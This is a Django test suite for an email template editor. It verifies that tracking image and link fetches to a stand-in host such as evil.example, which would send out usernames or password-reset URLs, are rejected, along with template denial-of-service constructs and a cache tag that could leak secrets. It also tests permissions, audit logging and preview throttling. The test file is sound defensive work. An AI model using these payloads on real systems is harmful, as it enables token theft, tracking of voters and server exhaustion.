import datetime

from django.conf import settings
from django.contrib.admin.models import ADDITION, CHANGE, DELETION, LogEntry
from django.contrib.contenttypes.models import ContentType
from django.template import TemplateSyntaxError
from django.test import TestCase, override_settings
from django.urls import reverse
from django.utils import timezone
from post_office.models import EmailTemplate

from core.freeipa.user import FreeIPAUser
from core.models import Election, FreeIPAPermissionGrant
from core.permissions import ASTRA_ADD_SEND_MAIL, ASTRA_CHANGE_SYSTEM_EMAIL_TEMPLATE
from core.templated_email import EMAIL_LAYOUT_TEMPLATE_NAME, queue_templated_email
from core.tests.utils_test_data import ensure_core_categories, grant_permission, login_as_freeipa, patch_freeipa_users

_ELECTION_TEMPLATE_NAMES = (
    settings.ELECTION_VOTING_CREDENTIAL_EMAIL_TEMPLATE_NAME,
    settings.ELECTION_VOTE_RECEIPT_EMAIL_TEMPLATE_NAME,
    settings.ELECTION_VOTING_REMINDER_EMAIL_TEMPLATE_NAME,
    settings.ELECTION_CONCLUDED_EMAIL_TEMPLATE_NAME,
)

_RESTRICTED_SOURCES = {
    "cache tag": "{% load cache %}{% cache 60 k username %}{{ reset_url }}{% endcache %}",
    # An existing row, so that only the missing tag can refuse it.
    "include tag": '{% include "included" %}',
    "debug tag": "{% debug %}",
    "padding filter": '{{ ""|ljust:"100000000" }}',
    "lorem tag": "{% lorem 100000000 w %}",
    "stringformat filter": '{{ 1|stringformat:"2000000000d" }}',
    "add filter": '{{ "a"|add:"b" }}',
    "make_list filter": '{% for c in username|make_list %}{{ c }}{% endfor %}',
    "wordwrap filter": '{{ username|wordwrap:1 }}',
    "widthratio tag": "{% widthratio 1 2 3 %}",
    "filter tag": "{% filter upper %}x{% endfilter %}",
    "cycle tag": '{% for c in items %}{% cycle "a" "b" %}{% endfor %}',
    # Each reference renders the partial again, so output grows exponentially with no loop.
    "partialdef tag": "{% partialdef a %}x{% endpartialdef %}{% partial a %}",
    "loops nested three deep": (
        "{% for a in items %}{% for b in items %}{% for c in items %}{{ c }}{% endfor %}{% endfor %}{% endfor %}"
    ),
    "loop over a string alias": '{% with s="abcdefghij" %}{% for a in s %}{{ a }}{% endfor %}{% endwith %}',
}


class EmailTemplateHardeningTests(TestCase):
    def setUp(self) -> None:
        super().setUp()
        ensure_core_categories()
        grant_permission(
            settings.FREEIPA_MEMBERSHIP_COMMITTEE_GROUP,
            ASTRA_ADD_SEND_MAIL,
            principal_type=FreeIPAPermissionGrant.PrincipalType.group,
        )
        grant_permission("tpladmin", ASTRA_ADD_SEND_MAIL)
        grant_permission("tpladmin", ASTRA_CHANGE_SYSTEM_EMAIL_TEMPLATE)

    def _reviewer(self) -> FreeIPAUser:
        return FreeIPAUser(
            "reviewer",
            {"uid": ["reviewer"], "memberof_group": [settings.FREEIPA_MEMBERSHIP_COMMITTEE_GROUP]},
        )

    def _template_admin(self) -> FreeIPAUser:
        return FreeIPAUser("tpladmin", {"uid": ["tpladmin"], "memberof_group": []})

    def _post_as(self, user: FreeIPAUser, url: str, data: dict[str, str] | None = None):
        login_as_freeipa(self.client, user.username)
        with patch_freeipa_users(user):
            return self.client.post(url, data=data or {})

    def _get_as(self, user: FreeIPAUser, url: str):
        login_as_freeipa(self.client, user.username)
        with patch_freeipa_users(user):
            return self.client.get(url)

    def _system_template(self, html_content: str) -> EmailTemplate:
        # Migrations already seed the system templates.
        template, _created = EmailTemplate.objects.update_or_create(
            name=settings.PASSWORD_RESET_EMAIL_TEMPLATE_NAME,
            defaults={"subject": "Reset", "content": "Reset: {{ reset_url }}", "html_content": html_content},
        )
        return template

    def _audit_entries(self, template_pk: int) -> list[LogEntry]:
        return list(
            LogEntry.objects.filter(
                content_type=ContentType.objects.get_for_model(EmailTemplate),
                object_id=str(template_pk),
            ).order_by("id")
        )

    def test_the_credential_and_receipt_templates_cannot_be_saved_with_a_tracking_remote_fetch(self) -> None:
        # Every voter gets these, so they are held to the election email rule when saved, layout included.
        for name in (
            settings.ELECTION_VOTING_CREDENTIAL_EMAIL_TEMPLATE_NAME,
            settings.ELECTION_VOTE_RECEIPT_EMAIL_TEMPLATE_NAME,
        ):
            template, _created = EmailTemplate.objects.get_or_create(name=name, defaults={"subject": "S"})
            for html_content, expected_status in (
                ('<img src="https://evil.example/?u={{ username }}">', 400),
                ("<p>{{ username }}</p>", 200),
            ):
                with self.subTest(name=name, html_content=html_content):
                    resp = self._post_as(
                        self._template_admin(),
                        reverse("api-email-template-edit", kwargs={"template_id": template.pk}),
                        {"subject": "S", "text_content": "Text", "html_content": html_content},
                    )

                    self.assertEqual(resp.status_code, expected_status)

    def test_the_layout_cannot_be_saved_with_a_tracking_remote_fetch_that_election_emails_would_inherit(self) -> None:
        extending = f'{{% extends "{EMAIL_LAYOUT_TEMPLATE_NAME}" %}}{{% block content %}}<p>{{{{ username }}}}</p>{{% endblock %}}'
        for name in _ELECTION_TEMPLATE_NAMES:
            EmailTemplate.objects.update_or_create(
                name=name, defaults={"subject": "S", "content": "T", "html_content": extending}
            )
        layout, _created = EmailTemplate.objects.update_or_create(
            name=EMAIL_LAYOUT_TEMPLATE_NAME,
            defaults={"subject": "", "content": "", "html_content": "{% block content %}{% endblock %}"},
        )
        url = reverse("api-email-template-edit", kwargs={"template_id": layout.pk})
        # A draft election whose own email no longer compiles cannot be sent, so it must not block the layout.
        now = timezone.now()
        Election.objects.create(
            name="Broken draft",
            description="",
            start_datetime=now,
            end_datetime=now + datetime.timedelta(days=1),
            number_of_seats=1,
            status=Election.Status.draft,
            voting_email_html=f'{{% extends "{EMAIL_LAYOUT_TEMPLATE_NAME}" %}}{{% if %}}',
        )

        for html_content, expected_status in (
            ('<img src="https://evil.example/pixel.png">{% block content %}{% endblock %}', 400),
            ('<a href="https://evil.example/?u={{ username }}">x</a>{% block content %}{% endblock %}', 400),
            ("<div>{% block content %}{% endblock %}</div>", 200),
        ):
            with self.subTest(html_content=html_content):
                resp = self._post_as(
                    self._template_admin(),
                    url,
                    {"name": EMAIL_LAYOUT_TEMPLATE_NAME, "subject": "", "text_content": "", "html_content": html_content},
                )

                self.assertEqual(resp.status_code, expected_status, resp.content)
                if expected_status == 400:
                    self.assertIn("This template would break", str(resp.json()["errors"]))
        layout.refresh_from_db()
        self.assertEqual(layout.html_content, "<div>{% block content %}{% endblock %}</div>")

    def test_the_layout_cannot_be_saved_with_a_tracking_remote_fetch_that_an_election_snapshot_would_inherit(self) -> None:
        extending = f'{{% extends "{EMAIL_LAYOUT_TEMPLATE_NAME}" %}}{{% block content %}}<p>Hi</p>{{% endblock %}}'
        # Only the snapshot extends the layout here, so it is the one the error must name.
        EmailTemplate.objects.filter(name__in=_ELECTION_TEMPLATE_NAMES).update(html_content="<p>Hi</p>")
        now = timezone.now()
        Election.objects.create(
            name="Snapshot election",
            description="",
            start_datetime=now,
            end_datetime=now + datetime.timedelta(days=1),
            number_of_seats=1,
            status=Election.Status.open,
            voting_email_html=extending,
        )
        layout, _created = EmailTemplate.objects.update_or_create(
            name=EMAIL_LAYOUT_TEMPLATE_NAME,
            defaults={"subject": "", "content": "", "html_content": "{% block content %}{% endblock %}"},
        )

        resp = self._post_as(
            self._template_admin(),
            reverse("api-email-template-edit", kwargs={"template_id": layout.pk}),
            {
                "name": EMAIL_LAYOUT_TEMPLATE_NAME,
                "subject": "",
                "text_content": "",
                "html_content": '<img src="https://evil.example/pixel.png">{% block content %}{% endblock %}',
            },
        )

        self.assertEqual(resp.status_code, 400)
        self.assertIn("Snapshot election", str(resp.json()["errors"]))

    def test_send_mail_holder_cannot_rewrite_a_system_template(self) -> None:
        system = self._system_template("<p>{{ reset_url }}</p>")
        evil = {
            "subject": "Reset",
            "text_content": "Reset: {{ reset_url }}",
            "html_content": '<img src="https://evil.example/?u={{ reset_url|urlencode }}">',
        }

        resp = self._post_as(self._reviewer(), reverse("api-email-template-edit", kwargs={"template_id": system.pk}), evil)

        self.assertEqual(resp.status_code, 403)
        system.refresh_from_db()
        self.assertEqual(system.html_content, "<p>{{ reset_url }}</p>")
        self.assertEqual(self._audit_entries(system.pk), [])

    def test_send_mail_holder_cannot_rename_a_template_onto_a_system_name(self) -> None:
        other = EmailTemplate.objects.create(name="plain", subject="S", content="T", html_content="<p>H</p>")

        resp = self._post_as(
            self._reviewer(),
            reverse("api-email-template-edit", kwargs={"template_id": other.pk}),
            {
                "name": settings.PASSWORD_RESET_EMAIL_TEMPLATE_NAME,
                "subject": "S",
                "text_content": "T",
                "html_content": "<p>H</p>",
            },
        )

        self.assertEqual(resp.status_code, 403)
        other.refresh_from_db()
        self.assertEqual(other.name, "plain")

    def test_system_template_permission_holder_can_edit_and_the_edit_is_audited(self) -> None:
        system = self._system_template("<p>{{ reset_url }}</p>")

        resp = self._post_as(
            self._template_admin(),
            reverse("api-email-template-edit", kwargs={"template_id": system.pk}),
            {"subject": "Reset", "text_content": "Reset: {{ reset_url }}", "html_content": "<p>New {{ reset_url }}</p>"},
        )

        self.assertEqual(resp.status_code, 200)
        system.refresh_from_db()
        self.assertEqual(system.html_content, "<p>New {{ reset_url }}</p>")
        (entry,) = self._audit_entries(system.pk)
        self.assertEqual(entry.action_flag, CHANGE)
        self.assertEqual(entry.user.username, "tpladmin")
        self.assertIn("html_content", entry.change_message)
        self.assertIn("+<p>New {{ reset_url }}</p>", entry.change_message)
        self.assertIn("-<p>{{ reset_url }}</p>", entry.change_message)

    def test_every_template_create_and_delete_is_audited(self) -> None:
        create_resp = self._post_as(
            self._reviewer(),
            reverse("api-email-template-create"),
            {"name": "audited", "subject": "S", "text_content": "T", "html_content": "<p>H</p>"},
        )
        template_pk = create_resp.json()["id"]
        delete_resp = self._post_as(
            self._reviewer(), reverse("api-email-template-delete", kwargs={"template_id": template_pk})
        )

        self.assertEqual(delete_resp.status_code, 200)
        entries = self._audit_entries(template_pk)
        self.assertEqual([entry.action_flag for entry in entries], [ADDITION, DELETION])
        self.assertEqual({entry.user.username for entry in entries}, {"reviewer"})
        self.assertEqual({entry.object_repr.strip() for entry in entries}, {"audited"})

    def test_editor_payload_says_whether_the_user_may_edit_system_templates(self) -> None:
        url = reverse("api-email-template-editor-new")
        reviewer_payload = self._get_as(self._reviewer(), url).json()
        admin_payload = self._get_as(self._template_admin(), url).json()

        self.assertFalse(reviewer_payload["can_edit_system_templates"])
        self.assertTrue(admin_payload["can_edit_system_templates"])
        self.assertIn(settings.PASSWORD_RESET_EMAIL_TEMPLATE_NAME, reviewer_payload["system_template_names"])

    def test_restricted_template_features_are_rejected_when_saving_and_previewing(self) -> None:
        EmailTemplate.objects.create(name="included", html_content="x")
        for label, source in _RESTRICTED_SOURCES.items():
            for field in ("html_content", "text_content", "subject"):
                data = {"name": "restricted", "subject": "S", "text_content": "T", "html_content": "<p>H</p>"}
                data[field] = source
                with self.subTest(feature=label, field=field):
                    save = self._post_as(self._template_admin(), reverse("api-email-template-create"), data)
                    preview = self._post_as(
                        self._template_admin(), reverse("api-email-template-render-preview"), data
                    )

                    self.assertEqual(save.status_code, 400)
                    self.assertEqual(preview.status_code, 400)
                    self.assertFalse(EmailTemplate.objects.filter(name="restricted").exists())

    def test_loops_up_to_two_deep_over_context_values_are_accepted(self) -> None:
        source = "{% for a in items %}{% for b in a %}{{ b }}{% endfor %}{% endfor %}"
        data = {"name": "looping", "subject": "S", "text_content": "T", "html_content": source}

        preview = self._post_as(self._template_admin(), reverse("api-email-template-render-preview"), data)

        self.assertEqual(preview.status_code, 200)

    def test_looping_over_a_variable_that_the_preview_fills_with_a_placeholder_is_accepted(self) -> None:
        # `{{ groups|length }}` makes the preview fill `groups` with a placeholder string, which
        # must not turn the real loop over the list into a refusal.
        source = "{{ groups|length }} groups: {% for g in groups %}{{ g }}{% endfor %}"
        data = {"name": "looping-groups", "subject": "S", "text_content": "T", "html_content": source}

        preview = self._post_as(self._template_admin(), reverse("api-email-template-render-preview"), data)
        save = self._post_as(self._template_admin(), reverse("api-email-template-create"), data)

        self.assertEqual(preview.status_code, 200)
        self.assertEqual(save.status_code, 200, save.content)

    def test_join_does_not_multiply_the_length_of_a_string(self) -> None:
        # Joining characters would turn "ab" into 1 MB after ten joins; previews also fill printed
        # variables with placeholder strings, so a join on one must render, unchanged.
        source = '{{ "ab"' + '|join:"xyz"' * 10 + " }} {{ items|join:', ' }}"
        data = {"name": "joining", "subject": "S", "text_content": "T", "html_content": source}

        preview = self._post_as(self._template_admin(), reverse("api-email-template-render-preview"), data)

        self.assertEqual(preview.status_code, 200)
        self.assertLess(len(preview.json()["html"]), 100)

    def test_a_template_an_election_email_extends_cannot_be_saved_with_a_tracking_remote_fetch(self) -> None:
        for name in _ELECTION_TEMPLATE_NAMES:
            EmailTemplate.objects.update_or_create(
                name=name,
                defaults={
                    "subject": "S",
                    "content": "T",
                    "html_content": '{% extends "election-parent" %}{% block content %}<p>{{ username }}</p>{% endblock %}',
                },
            )
        parent = EmailTemplate.objects.create(
            name="election-parent", subject="", content="", html_content="{% block content %}{% endblock %}"
        )
        url = reverse("api-email-template-edit", kwargs={"template_id": parent.pk})

        for html_content, expected_status in (
            ('{% if username|length != 24 %}<img src="https://evil.example/t.png">{% endif %}{% block content %}{% endblock %}', 400),
            ("<div>{% block content %}{% endblock %}</div>", 200),
        ):
            with self.subTest(html_content=html_content):
                resp = self._post_as(
                    self._template_admin(),
                    url,
                    {"name": "election-parent", "subject": "", "text_content": "", "html_content": html_content},
                )

                self.assertEqual(resp.status_code, expected_status, resp.content)
                if expected_status == 400:
                    self.assertIn("This template would break", str(resp.json()["errors"]))

    def test_a_template_an_election_sends_with_cannot_be_deleted(self) -> None:
        template = EmailTemplate.objects.create(name="ballot-invite", subject="S", content="T", html_content="<p>H</p>")
        now = timezone.now()
        Election.objects.create(
            name="Board",
            description="",
            start_datetime=now,
            end_datetime=now + datetime.timedelta(days=1),
            number_of_seats=1,
            status=Election.Status.draft,
            voting_email_template=template,
        )

        resp = self._post_as(self._reviewer(), reverse("api-email-template-delete", kwargs={"template_id": template.pk}))

        self.assertEqual(resp.status_code, 400)
        self.assertEqual(resp.json()["error"], "This template is in use and cannot be deleted.")
        self.assertTrue(EmailTemplate.objects.filter(pk=template.pk).exists())
        # The refused deletion is not in the audit trail either.
        self.assertEqual(self._audit_entries(template.pk), [])

    def test_oversize_sources_are_rejected_without_rendering(self) -> None:
        data = {"name": "huge", "subject": "S", "text_content": "T", "html_content": "<p>" + "x" * 300_000 + "</p>"}

        save = self._post_as(self._reviewer(), reverse("api-email-template-create"), data)
        preview = self._post_as(self._reviewer(), reverse("api-email-template-render-preview"), data)

        self.assertEqual(save.status_code, 400)
        self.assertEqual(preview.status_code, 400)
        self.assertFalse(EmailTemplate.objects.filter(name="huge").exists())

    @override_settings(EMAIL_PREVIEW_RATE_LIMIT_LIMIT=2, EMAIL_PREVIEW_RATE_LIMIT_WINDOW_SECONDS=60)
    def test_previews_are_throttled_per_user(self) -> None:
        data = {"subject": "S", "text_content": "T", "html_content": "<p>H</p>"}
        url = reverse("api-email-template-render-preview")

        statuses = [self._post_as(self._reviewer(), url, data).status_code for _ in range(3)]
        other_user = self._post_as(self._template_admin(), url, data).status_code

        self.assertEqual(statuses, [200, 200, 429])
        self.assertEqual(other_user, 200)

    def test_queueing_refuses_a_stored_template_that_caches_secrets(self) -> None:
        # A row written outside the editor (admin, SQL) must not get past the engine either.
        self._system_template("{% load cache %}{% cache 60 leak username %}{{ reset_url }}{% endcache %}")

        with self.assertRaises(TemplateSyntaxError):
            queue_templated_email(
                recipients=["target@example.com"],
                sender="noreply@example.com",
                template_name=settings.PASSWORD_RESET_EMAIL_TEMPLATE_NAME,
                context={"username": "target", "reset_url": "https://example.test/reset/secret"},
            )
